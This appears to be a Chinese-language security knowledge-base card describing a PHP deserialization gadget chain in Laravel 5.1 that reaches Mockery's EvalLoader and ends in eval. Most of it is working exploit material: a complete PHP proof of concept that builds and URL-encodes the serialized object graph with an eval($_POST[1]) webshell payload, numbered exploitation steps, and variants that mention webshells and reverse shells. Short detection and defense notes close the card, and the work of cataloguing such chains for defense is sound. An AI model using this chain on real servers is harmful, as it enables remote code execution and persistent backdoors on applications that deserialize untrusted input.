---
id: web-php-deserialization-laravel51-objectstatetoken-validator-evalloader-eval
title: Laravel 5.1 POP 链：ObjectStateToken __toString → Validator __call → EvalLoader::load eval 代码
type: scenario
domain: web
path: web/php/deserialization
technique: laravel51-pop-chain-validator-evalloader-eval
aliases:
- Laravel 5.1 EvalLoader
- Validator __call callClassBasedExtension
- Mockery EvalLoader eval
- DefaultGenerator make 任意值
- Laravel POP 链 eval
tags:
- php
- laravel
- deserialization
- pop-chain
- validation
- mockery
- eval
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V823
  verified_at: '2026-11-15T17:44:53+08:00'
  notes: 已对照原文全文与图19-28核对：ObjectStateToken::__toString→util->stringify(value) 触发 Validator::__call（Str::snake(substr(method,8))='y'）→extensions['y']→callExtension→callClassBasedExtension(explode('@') + container->make)，container=DefaultGenerator 使 make 返回 EvalLoader 实例→EvalLoader::load(MockDefinition)→class_exists(getClassName(),false) 为 false（config=DefaultGenerator 返回未定义类名 huahua）→eval("?>".getCode())，各跳板源码与截图（图21-28）一致。原文文末未贴最终 $_POST[1] 执行截图，卡片 confidence=medium 并已注明，合理。未验证点：卡片 PoC 未本地复跑且依赖目标含 mockery/prophecy；frontmatter 无 sources/source_url；Laravel 5.1 为复现环境非受影响区间，未 set affected_versions。dedup：与其他 Laravel/ThinkPHP/CakePHP eval 链 gadget 均不同，分卡成立。
---

## 一句话结论

Laravel 5.1 的第三条反序列化链：`WindowsPipes::__destruct` 触发 `ObjectStateToken::__toString`，其调用 `$this->util->stringify($this->value)` 进入 `Illuminate\Validation\Validator::__call`，把 `extensions['y']` 设为 `类名@方法` 后经 `callClassBasedExtension` 用 `container->make($class)`（由 `DefaultGenerator::__call` 返回 `EvalLoader`）调用 `EvalLoader::load(MockDefinition)`，最终 `eval("?>".$definition->getCode())` 执行 `MockDefinition::$code` 中的 PHP 代码。

## 原理

- **入口**：`WindowsPipes::__destruct() → removeFiles() → file_exists($obj)` 触发 `__toString()`；把 files 元素设为 `Prophecy\Argument\Token\ObjectStateToken`，其 `__toString()` 为 `sprintf('state(%s(), %s)', $this->name, $this->util->stringify($this->value))`，即调用 `$this->util` 的 `stringify` 方法并传入 `$this->value`。
- **Validator `__call`**：`$this->util` 设为 `Illuminate\Validation\Validator`；它没有 `stringify` 方法，触发 `__call('stringify', [$value])`。该方法取 `$rule = Str::snake(substr($method, 8))`：`substr('stringify', 8)` 为 `'y'`，因此命中 `extensions['y']`，调用 `callExtension('y', [$value])`。
- **callExtension → callClassBasedExtension**：`extensions['y']` 是字符串时进入 `callClassBasedExtension`，`list($class, $method) = explode('@', $callback)`；PoC 用 `'huahua@load'`，然后执行 `call_user_func_array([$this->container->make($class), $method], $parameters)`。`container` 设为 `Faker\DefaultGenerator`：它没有 `make` 方法，`__call` 返回 `$this->default`，把 default 设为 `Mockery\Loader\EvalLoader` 实例，于是实际调用 `EvalLoader->load($MockDefinition)`，参数由 `ObjectStateToken::$value` 控制。
- **eval sink**：`EvalLoader::load(MockDefinition $definition)` 先判断 `!class_exists($definition->getClassName(), false)`；`MockDefinition::getClassName()` 返回 `$this->config->getName()`，`config` 设为 `DefaultGenerator`、其 `__call` 返回任意未定义类名（如 `'huahua'`），使 `class_exists(..., false)` 为 false，随后执行 `eval("?>" . $definition->getCode())`；`getCode()` 直接返回 `$this->code`，即攻击者可控的 PHP 代码（如 `<?php eval($_POST[1]);`）。
- 该链的每个跳板都依赖“魔术方法 + 可控属性”把不存在的方法调用转成攻击者选择的方法/返回值，最终落到 Mockery 的 eval sink。

## 触发条件

- 目标运行 Laravel 5.1 且存在不可信 `unserialize()` 输入。
- `WindowsPipes`、`ObjectStateToken`、`Illuminate\Validation\Validator`、`Faker\DefaultGenerator`、`Mockery\Loader\EvalLoader`、`Mockery\Generator\MockDefinition` 类可加载（Laravel 5.1 dev 依赖中包含 mockery/prophecy）。
- eval 未被禁用（disable_functions 不含 eval；eval 是语言结构通常无法禁用）。

## 利用步骤

1. 构造对象图：`WindowsPipes.files=[ObjectStateToken]`；`ObjectStateToken.util=Validator`、`value=MockDefinition`。
2. `Validator.extensions=['y'=>'huahua@load']`、`Validator.container=DefaultGenerator(default=EvalLoader 实例)`。
3. `MockDefinition.config=DefaultGenerator(default='huahua')`（未定义的类名）、`MockDefinition.code='<?php eval($_POST[1]);'`。
4. 序列化并 urlencode，提交到反序列化点；请求中携带 `1=<命令>` 即执行。
5. 若目标未自动加载 Prophecy/Mockery 类，需要目标处于包含这些开发依赖的环境（文中 Laravel 5.1 环境满足）。

## PoC

```php
<?php
namespace Mockery\Loader;
class EvalLoader {}

namespace Faker;
use Mockery\Loader\EvalLoader;
class DefaultGenerator {
    public $default;
    public function __construct(){ $this->default = new EvalLoader(); }
}

namespace Illuminate\Validation;
use Faker\DefaultGenerator;
class Validator {
    protected $extensions = [];
    protected $container;
    public function __construct(){
        $this->extensions['y'] = 'huahua@load';
        $this->container = new DefaultGenerator();
    }
}

namespace Mockery\Generator;
use Faker\DefaultGenerator;
class MockDefinition {
    protected $config;
    protected $code;
    public function __construct(){
        $this->config = new DefaultGenerator();
        $this->config->default = 'huahua';       // 未定义类名，绕过 class_exists
        $this->code = '<?php eval($_POST[1]);';
    }
}

namespace Prophecy\Argument\Token;
use Illuminate\Validation\Validator;
use Mockery\Generator\MockDefinition;
class ObjectStateToken {
    private $util;
    private $value;
    public function __construct(){
        $this->util = new Validator();
        $this->value = new MockDefinition();
    }
}

namespace Symfony\Component\Process\Pipes;
use Prophecy\Argument\Token\ObjectStateToken;
class WindowsPipes {
    private $files = array();
    public function __construct(){ $this->files = array(new ObjectStateToken()); }
}
echo urlencode(serialize(new \Symfony\Component\Process\Pipes\WindowsPipes()));
```

说明：原文已用调试截图验证可调用到 `EvalLoader::load` 且 `MockDefinition` 的类名/代码可控，但文末未贴最终 `$_POST[1]` 命令执行的截图；完整 PoC 为按源码构造，复现时需先确认目标依赖版本。

## 变体与关联

- 变体：`Validator.extensions` 里的 rule 名由 `substr($method, 8)` 决定，换触发方法名即可用其他单字符 rule；`callback` 也可换成其他 `类@方法` 组合，只要容器能返回对应对象。
- 变体：`MockDefinition.code` 可写任意 PHP（写 webshell、反弹 shell），eval 前会拼接 `?>`，因此代码中可继续用 `<?php ...` 或直接内联语句。
- 关联：同入口的另外两条链 [[web-php-deserialization-laravel51-windowspipes-view-validgenerator-system]]、[[web-php-deserialization-laravel51-windowspipes-view-databasemanager-call-user-func]]。
- 边界：目标精简依赖（无 mockery/prophecy）、类名/属性可见性随版本变化、自动加载受限时链会断。

## 检测与防御

- 检测：序列化数据中出现 `ObjectStateToken`、`EvalLoader`、`MockDefinition`、`ValidGenerator` 等 gadget 类名；请求体带 `eval(` 代码或后续 `$_POST` 参数复用。
- 防御：禁止不可信 `unserialize()`，使用 JSON；生产环境移除 mockery/prophecy 等开发依赖；升级 Laravel；对反序列化输入做类白名单与完整性校验。
